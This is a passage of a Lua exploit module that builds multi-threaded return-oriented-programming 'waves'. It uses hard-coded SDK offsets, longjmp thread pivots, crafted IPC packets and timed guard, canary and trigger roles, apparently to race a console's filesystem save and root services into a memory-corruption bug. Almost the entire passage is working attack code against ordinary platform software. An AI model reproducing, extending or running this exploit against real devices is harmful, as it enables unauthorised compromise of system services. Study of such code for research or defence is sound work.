            saveClones             = save_clones,
            rootClones             = root_clones,
            triggerHandle          = trigger_handle,
            extentTriggerHandle    = extent_trigger_handle,
            pinHandle              = 0,
            candidateHandle        = 0,
            extraStorages          = {},
        }
    }
end

-- ---------------------------------------------------------------------------
-- 3. 13-Worker Pthread + `longjmp` ROP Wave Infrastructure
-- ---------------------------------------------------------------------------
function M.build_wave_infrastructure(rt, config, REQ, pin_pkt, clear_pkt, pre_pkt,
    save_mount, save_role_paths, save_clones, root_clones, storage_handle, root_session,
    trigger_buf, gates, pin_session)

    local SDK = rt.SDK
    local O   = P.OFFSETS.SDK
    local EVENT_WAIT   = SDK + O.EVENT_WAIT
    local EVENT_SIGNAL = SDK + O.EVENT_SIGNAL
    local SLEEP_SVC    = SDK + O.SVC_SLEEP_THREAD
    local TICK         = SDK + O.OS_TICK
    local SEND_USER    = SDK + O.SVC_SEND_SYNC_USER
    local MEMCPY       = SDK + O.MEMCPY
    local MEMSET       = SDK + O.MEMSET
    local DO_COMMIT    = SDK + 0x6EFD0
    local GET_ENTRY    = SDK + 0x57810
    local RENAME_FILE  = SDK + 0x57670

    local function WAIT(g)     return {fn = EVENT_WAIT,   args = {g, 0, 0, 0}} end
    local function SIGNAL(g)   return {fn = EVENT_SIGNAL, args = {g, 0, 0, 0}} end
    local function SLEEP(ns)
        local scaled = math_floor((ns or 0) * rt.sleep_scale + 0.5)
        return {fn = SLEEP_SVC, args = {scaled, 0, 0, 0}}
    end
    local function TICK_CALL() return {fn = TICK,         args = {0, 0, 0, 0}} end
    local function SEND(pkt, h)
        return {fn = SEND_USER, args = {pkt, 0x1000, h, 0}, is_send = true, pkt = pkt}
    end
    local function SETB(dst, v) return {fn = MEMSET,      args = {dst, v, 1, 0}} end
    local function MCPY(dst, src, len) return {fn = MEMCPY, args = {dst, src, len, 0}} end

    local save_cmif_available = false
    for i = 1, 6 do
        if save_clones[i] and save_clones[i] ~= 0 then
            save_cmif_available = true
            break
        end
    end
    -- Real save CMIF clients are required for the P2 race shape. The in-process
    -- FileSystemAccessor path is only a debugging fallback when explicitly
    -- requested and no save CMIF clones exist.
    local direct_enabled = _G.S2_USE_FSDIRECT == true and not save_cmif_available
        and save_mount and save_mount.accessor and save_mount.accessor ~= 0
        and save_mount.impl and save_mount.impl ~= 0
    local direct_steps = {}
    if direct_enabled then
        direct_steps[1] = {fn = DO_COMMIT, args = {save_mount.impl, 0, 0, 0}}
        direct_steps[7] = {fn = GET_ENTRY, args = {
            save_mount.accessor, save_role_paths.canary_out, save_role_paths.canary_path, 0}}
        direct_steps[8] = {fn = RENAME_FILE, args = {
            save_mount.accessor, save_role_paths.filler_old, save_role_paths.filler_new, 0}}
        direct_steps[9] = {fn = RENAME_FILE, args = {
            save_mount.accessor, save_role_paths.filler_old, save_role_paths.filler_new, 0}}
        direct_steps[11] = {fn = RENAME_FILE, args = {
            save_mount.accessor, save_role_paths.guard_old, save_role_paths.guard_new, 0}}
        direct_steps[12] = {fn = RENAME_FILE, args = {
            save_mount.accessor, save_role_paths.guard_old, save_role_paths.guard_new, 0}}
        direct_steps[13] = {fn = GET_ENTRY, args = {
            save_mount.accessor, save_role_paths.trigger_out, save_role_paths.trigger_path, 0}}
    end

    local role_handles = {
        save_clones[1],                -- 0: commit
        storage_handle,                -- 1: bottleneck
        root_clones[1],                -- 2: frag0
        root_clones[2],                -- 3: frag1
        root_clones[3],                -- 4: frag2
        root_clones[4],                -- 5: frag3
        save_clones[2],                -- 6: canary
        save_clones[3],                -- 7: filler0
        save_clones[4],                -- 8: filler1
        {u32 = gates.groupSessionSlot},-- 9: release (dynamic u32 from groupSessionSlot)
        save_clones[5],                -- 10: guard0
        save_clones[6],                -- 11: guard1
        {u32 = gates.triggerHandleSlot}-- 12: trigger (dynamic u32 from triggerHandleSlot)
    }

    local plans = {}
    local send_logical_idx = {}
    local pin_logical_idx, clear_logical_idx, pre_logical_idx = -1, -1, -1
    local role_direct = {}

    -- Phase 2.3 deterministic shot: only config.WORKER_IDS launch; every other role
    -- gets a bare SLEEP(0) frame. Guard roles wait on groupReleasedGate and take their
    -- SHOT_PLAN_GUARD_DELAYS slot; the last guard role signals the trigger.
    local det_shot = (config.DET_SHOT == true)
    local launched = {}
    local guard_pos = {}
    local last_guard_role = 11
    if det_shot then
        for _, id in ipairs(config.WORKER_IDS or {}) do launched[id] = true end
        if type(config.GUARD_ROLES) == "table" then
            for k, r in ipairs(config.GUARD_ROLES) do guard_pos[r] = k end
            last_guard_role = config.GUARD_ROLES[#config.GUARD_ROLES]
        end
    end

    for i = 0, 12 do
        if det_shot and not launched[i + 1] then
            plans[i + 1] = {SLEEP(0)}
            send_logical_idx[i + 1] = -1
            role_direct[i + 1] = false
        else
            local steps = {WAIT(gates.masterGate)}
            if det_shot and guard_pos[i] then
                steps[#steps + 1] = WAIT(gates.groupReleasedGate)
                steps[#steps + 1] = SLEEP(config.guardDelays[guard_pos[i]])
            elseif i < 10 then
                steps[#steps + 1] = SLEEP(config.roleDelays[i + 1])
            elseif i < 12 then
                steps[#steps + 1] = WAIT(gates.groupReleasedGate)
                steps[#steps + 1] = SLEEP(config.guardDelays[i - 9])
            else
                -- Role 12 (trigger)
                steps[#steps + 1] = SLEEP(config.triggerInitialDelayNs or 2400000)
                steps[#steps + 1] = WAIT(gates.groupReleasedGate)
                steps[#steps + 1] = WAIT(gates.guardLaunchedGate)
                steps[#steps + 1] = SLEEP(400000)
                steps[#steps + 1] = MCPY(gates.spacingDecision, gates.spacingPreset, 4)
                steps[#steps + 1] = WAIT(gates.bottleneckDoneGate)
                steps[#steps + 1] = MCPY(gates.sampledCompleted, gates.completedFlag, 4)
                steps[#steps + 1] = MCPY(gates.sampledEarlyHole, gates.earlyHole, 4)
                -- Dynamic 1-byte zero copy if any guard flag is non-zero
                steps[#steps + 1] = MCPY(trigger_buf, gates.zeroByte, {u32 = gates.sampledCompleted})
                steps[#steps + 1] = MCPY(trigger_buf, gates.zeroByte, {u32 = gates.sampledEarlyHole})
                steps[#steps + 1] = MCPY(trigger_buf, gates.zeroByte, {u32 = gates.spacingDecision})
            end

            if i == 9 then
                steps[#steps + 1] = TICK_CALL()
                -- After appending the pre-send TICK, #steps is the count and also
                -- the zero-based index of the next appended call (the send).
                pin_logical_idx = #steps
                steps[#steps + 1] = SEND(pin_pkt,
                    (pin_session and pin_session ~= 0) and pin_session or root_session)
                steps[#steps + 1] = TICK_CALL()

                steps[#steps + 1] = TICK_CALL()
                clear_logical_idx = #steps
                steps[#steps + 1] = SEND(clear_pkt, root_session)
                steps[#steps + 1] = TICK_CALL()

                steps[#steps + 1] = TICK_CALL()
                pre_logical_idx = #steps
                steps[#steps + 1] = SEND(pre_pkt, root_session)
                steps[#steps + 1] = TICK_CALL()
            end

            if i == last_guard_role then
                steps[#steps + 1] = MCPY(gates.earlyHole, gates.bottleneckFinished, 4)
                steps[#steps + 1] = SIGNAL(gates.guardLaunchedGate)
            end

            steps[#steps + 1] = TICK_CALL()
            send_logical_idx[i + 1] = #steps -- 0-based logical index of role's main SEND
            local main_step
            if direct_steps[i + 1] and not det_shot then
                role_direct[i + 1] = true
                main_step = direct_steps[i + 1]
            else
                role_direct[i + 1] = false
                main_step = SEND(REQ[i + 1], role_handles[i + 1])
            end
            main_step.is_main = true
            steps[#steps + 1] = main_step
            steps[#steps + 1] = TICK_CALL()

            if i == 1 then
                steps[#steps + 1] = SETB(gates.bottleneckFinished, 1)
                steps[#steps + 1] = SIGNAL(gates.bottleneckDoneGate)
            end
            if i == 9 then
                steps[#steps + 1] = SIGNAL(gates.groupReleasedGate)
            end
            if i == 0 or (i >= 2 and i <= 8) or i == 10 or i == 11 then
                steps[#steps + 1] = SETB(gates.completedFlag, 1)
                steps[#steps + 1] = SETB(gates.roleDoneFlags + i, 1)
            end
            plans[i + 1] = steps
        end
    end

    -- Allocate 13 worker frame arenas (0x10000 each) + 13 snapshot arenas
    local FRAME_LIMIT = 0x10000
    local frames_arena = rt.alloc_page(26 * FRAME_LIMIT)
    local workers = {}
    for i = 1, 13 do
        local base = frames_arena + (i - 1) * FRAME_LIMIT
        local snap = frames_arena + (13 + i - 1) * FRAME_LIMIT
        local slot = gates.pthreadSlots + (i - 1) * 16
        local built = rt.write_worker_frame(base, FRAME_LIMIT, plans[i], snap)
        workers[i] = {
            index    = i,
            base     = base,
            limit    = FRAME_LIMIT,
            snapshot = snap,
            slot     = slot,
            plans    = plans[i],
            proof    = built.proof,
            send_li  = send_logical_idx[i],
        }
    end

    return {
        workers           = workers,
        plans             = plans,
        sendLogicalIdx    = send_logical_idx,
        pinLogicalIdx     = pin_logical_idx,
        clearLogicalIdx   = clear_logical_idx,
        preLogicalIdx     = pre_logical_idx,
        roleHandles       = role_handles,
        framesArena       = frames_arena,
        frameLimit        = FRAME_LIMIT,
        saveCmifAvailable = save_cmif_available,
        saveRolesAvailable = save_cmif_available or direct_enabled,
        roleDirect        = role_direct,
        defaultRoleList   = (det_shot and config.WORKER_IDS) or nil,
    }
end

-- Initialize/clear the 4 LightEventType gates before a wave
function M.reset_gates(rt, gates)
    local SDK = rt.SDK
    local INIT = SDK + P.OFFSETS.SDK.EVENT_INIT
    local CLEAR = SDK + P.OFFSETS.SDK.EVENT_CLEAR
    local evs = {gates.masterGate, gates.bottleneckDoneGate, gates.groupReleasedGate, gates.guardLaunchedGate}
    if not gates.initialized then
        rt.memset(gates.block, 0, 0x1000)
        for _, g in ipairs(evs) do
            rt.N.call_deep(INIT, g, 0, 0, 0, 0)
        end
        gates.initialized = true
    else
        -- EventType contains nn::os CriticalSection/ConditionVariable state.
        -- Re-initializing it every wave without Finalize is unsafe; clear the
        -- manual-reset events like upstream events.clear() instead.
        for _, g in ipairs(evs) do
            rt.N.call_deep(CLEAR, g, 0, 0, 0, 0)
        end
        rt.memset(gates.block + 0x400, 0, 0xC00)
    end
end

-- Reset packets, gates, and worker frames from RAM snapshots
function M.reset_wave_state(rt, setup)
    M.reset_gates(rt, setup.gates)
    -- Packets are pre-padded to 0x200 at setup (v1.3.3-opt); a single wr
    -- restores the exact bytes the old memset+wr pair produced.  Fall back
    -- to memset+wr if a packet ever arrives unpadded.
    for i = 1, 13 do
        if #setup.reqStrs[i] < 0x200 then rt.memset(setup.REQ[i], 0, 0x200) end
        rt.wr(setup.REQ[i], setup.reqStrs[i])
    end
    if #setup.pinStr1009 < 0x200 then
        rt.memset(setup.clearPkt, 0, 0x200)
        rt.memset(setup.prePkt, 0, 0x200)
    end
    rt.wr(setup.clearPkt, setup.pinStr1009)
    rt.wr(setup.prePkt, setup.pinStr1009)

    local workers = setup.waveData.workers
    for i = 1, 13 do
        local w = workers[i]
        rt.memcpy(w.base, w.snapshot, w.proof.bytes)
    end
end

-- Read a logical call's 64-bit result from a worker frame (returns nil if SENTINEL)
function M.read_logical_result(rt, worker, logical_idx0)
    local native_idx0 = worker.proof.logicalResultIndices[logical_idx0 + 1]
    if not native_idx0 then return nil end
    local cell_addr = worker.base + worker.proof.resultsOffset + native_idx0 * 8
    local raw8 = rt.rd(cell_addr, 8)
    if raw8 == P.SENTINEL_BYTES then return nil end
    return P.u64(raw8, 0)
end

-- Batched logical-result reader (v1.3.7 candidate, _G.S2_WAVE_READ_BATCH):
-- once a wave has joined, the worker result arrays are final.  The reader
-- copies each worker's whole (nativeCalls + 2) x 8 result block once and
-- answers every logical lookup from those cached bytes.  Same values as
-- read_logical_result (including nil for SENTINEL cells and for missing
-- logical indices); only the number of rt.rd calls drops from one per lookup
-- to one per worker.  Never use it while a wave is still running
-- (execute_wave polls cells live).
function M.new_logical_reader(rt)
    local cache = {}
    return function(rt_, worker, logical_idx0)
        local native_idx0 = worker.proof.logicalResultIndices[logical_idx0 + 1]
        if not native_idx0 then return nil end
        local block = cache[worker]
        if block == nil then
            local nc = worker.proof.nativeCalls
            if type(nc) ~= "number" then
                return M.read_logical_result(rt_, worker, logical_idx0)
            end
            block = rt_.rd(worker.base + worker.proof.resultsOffset, (nc + 2) * 8)
            cache[worker] = block
        end
        local raw8 = str_sub(block, native_idx0 * 8 + 1, native_idx0 * 8 + 8)
        if raw8 == P.SENTINEL_BYTES then return nil end
        return P.u64(raw8, 0)
    end
end

-- Execute one wave locally in Lua (zero network traffic).
-- roles: optional 1-based worker index subset (Phase 2.2 pin mini wave uses
-- {1, 7, 10} = commit/canary/release). nil = all 13 workers (v1.1.0 path).
function M.execute_wave(rt, setup, roles)
    local N              = rt.N
    local SDK            = rt.SDK
    local MAIN           = N.main_base
    local LONGJMP        = SDK + P.OFFSETS.SDK.LONGJMP
    local EVENT_SIGNAL   = SDK + P.OFFSETS.SDK.EVENT_SIGNAL
    local workers        = setup.waveData.workers
    local gates          = setup.gates
    local role_list = roles
    if type(role_list) ~= "table" or #role_list == 0 then
        role_list = setup.waveData and setup.waveData.defaultRoleList
            or {1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13}
    end
    local expected = #role_list
    local t_ex0 = rt.now_ms()
    local function diag(msg)
        if _G.S2_EW_DIAG == true and N.log then
            N.log("[EW:" .. tostring(_G.S2_CURRENT_STAGE or "?") .. "] " .. tostring(msg))
        end
    end

    if setup.waveData.saveRolesAvailable == false then
        return {
            created = 0,
            started = 0,
            done = 0,
            joined = 0,
            workerStateSafe = true,
            failureReason = "save-roles-unavailable",
        }
    end

    local first_settle_ms = tonumber(_G.S2_FIRST_WAVE_SETTLE_MS)
        or tonumber(setup.FIRST_WAVE_SETTLE_MS) or 0
    if first_settle_ms > 0 then
        rt.wait_ms(first_settle_ms)
    end

    -- Read ThreadManager address
    local _gs = string.rep("\0", 0x100)
    _G._ew_gs = _gs
    local _sa = N.str_addr(_gs) + 0x18
    N.call_deep(SDK+0x489890, _sa, SDK+0xB0C158, 8, 0, 0)
    local _mp = 0
    for _i=7,0,-1 do _mp = _mp*256+(_gs:byte(_i+1) or 0) end
    local mgr = _mp + 0x68

    -- Thread entry now uses the sdk+0xAF860 pivot (reads frame/longjmp from the
    -- ThreadType at [th+0x60]/[th+0x68]), replacing the broken G_LOAD_X8_CALL5 /
    -- 0x0ADAB0 entry which could not see the frame because the wrapper clobbers
    -- the low stack. `arg` (historical) is ignored; the real frame is threaded
    -- via the ThreadType slots directly.
    local function create_thread(_entry, arg, stack_sz)
        local th = rt.create_thread_with_frame(arg, stack_sz)
        return (th and th ~= 0) and th or 0
    end

    local created = 0
    local created_list = {}
    for k = 1, expected do
        local i = role_list[k]
        local w = workers[i]
        local th = create_thread(SDK + 0x0ADAB0, w.base, 0x20000)
        if th > 0 and th < 281474976710656 then
            w.thread = th
            w.joined = false
            created = created + 1
            created_list[created] = i
        else
            w.thread = 0
            w.joined = true
            break
        end
    end
    diag("created=" .. tostring(created) .. "/" .. tostring(expected))
    local t_create1 = rt.now_ms()

    if created < expected then
        -- Unblock any created workers and join them cleanly
        N.call_deep(EVENT_SIGNAL, gates.masterGate, 0, 0, 0, 0)
        N.call_deep(EVENT_SIGNAL, gates.groupReleasedGate, 0, 0, 0, 0)
        N.call_deep(EVENT_SIGNAL, gates.guardLaunchedGate, 0, 0, 0, 0)
        N.call_deep(EVENT_SIGNAL, gates.bottleneckDoneGate, 0, 0, 0, 0)
        local safe = true
        local joined = 0
        for k = 1, #created_list do
            local w = workers[created_list[k]]
            if w.thread ~= 0 then
                local jrc = rt.join_thread(w.thread)
                if jrc == 0 then w.joined = true; joined = joined + 1 else safe = false end
            end
        end
        return {created = created, started = created, done = 0, joined = joined, workerStateSafe = safe}
    end

    -- Let all pthreads park on masterGate (20 ms settle)
    rt.sleep_ns(20000000)
    diag("settled")
    local t_sleep1 = rt.now_ms()
    local t_sig0 = t_sleep1
    local signal_rc = P.u32_norm(N.call_deep(EVENT_SIGNAL, gates.masterGate, 0, 0, 0, 0))
    local t_sig1 = rt.now_ms()
    diag("master_signaled rc=" .. tostring(signal_rc))
    -- Keep main thread asleep for 30 ms while the workers run the 0..4 ms window
    rt.sleep_ns(30000000)
    local t_sleep2 = rt.now_ms()
    local deadline = rt.now_ms() + 25000

    local done = 0
    while true do
        done = 0
        for k = 1, expected do
            local w = workers[role_list[k]]
            local post_tick = M.read_logical_result(rt, w, w.send_li + 1)
            if post_tick ~= nil then done = done + 1 end
        end
        if done == expected or rt.now_ms() >= deadline then break end
        rt.sleep_ns(1000000)
    end
    if done < expected then
        local miss = {}
        for k = 1, expected do
            local i = role_list[k]
            local w = workers[i]
            if M.read_logical_result(rt, w, w.send_li + 1) == nil then
                miss[#miss + 1] = tostring(i)
            end
        end
        diag("poll_timeout done=" .. tostring(done) .. "/" .. tostring(expected)
            .. " miss=" .. tbl_concat(miss, ","))
    else
        diag("done=" .. tostring(expected))
    end

    diag("join_begin done=" .. tostring(done))
    local t_poll1 = rt.now_ms()
    local joined = 0
    local safe = true
    for k = 1, expected do
        local i = role_list[k]
        local w = workers[i]
        -- Wait for final cell of worker i before blocking in pthread_join
        local cell_deadline = rt.now_ms() + 10000
        local last_off = w.proof.resultOffset
        while rt.rd(w.base + last_off, 8) == P.SENTINEL_BYTES and rt.now_ms() < cell_deadline do
            rt.sleep_ns(1000000)
        end
        if rt.rd(w.base + last_off, 8) ~= P.SENTINEL_BYTES then
            if done < expected then
                diag("joining w=" .. tostring(i))
            end
            local jrc = rt.join_thread(w.thread)
            if jrc == 0 then
                w.joined = true
                joined = joined + 1
            else
                safe = false
                diag("join_fail w=" .. tostring(i) .. " rc=" .. tostring(jrc))
            end
        else
            safe = false
            diag("cell_timeout w=" .. tostring(i))
        end
    end
    diag("joined=" .. tostring(joined) .. " safe=" .. tostring(safe))
    local t_join1 = rt.now_ms()

    return {
        created         = expected,
        started         = expected,
        done            = done,
        joined          = joined,
        workerStateSafe = safe,
        signalResult    = signal_rc,
        timing          = {
            create  = t_create1 - t_ex0,
            settle  = t_sleep1 - t_create1,
            signal  = t_sig1 - t_sig0,
            sleep30 = t_sleep2 - t_sig1,
            poll    = t_poll1 - t_sleep2,
            join    = t_join1 - t_poll1,
        },
    }
end

-- ---------------------------------------------------------------------------
-- 4. Payload & Profile Configuration, Wave Analysis, Campaign & Alias
-- ---------------------------------------------------------------------------
require("s2_wave").attach(M)
require("s2_det").attach(M)

return M
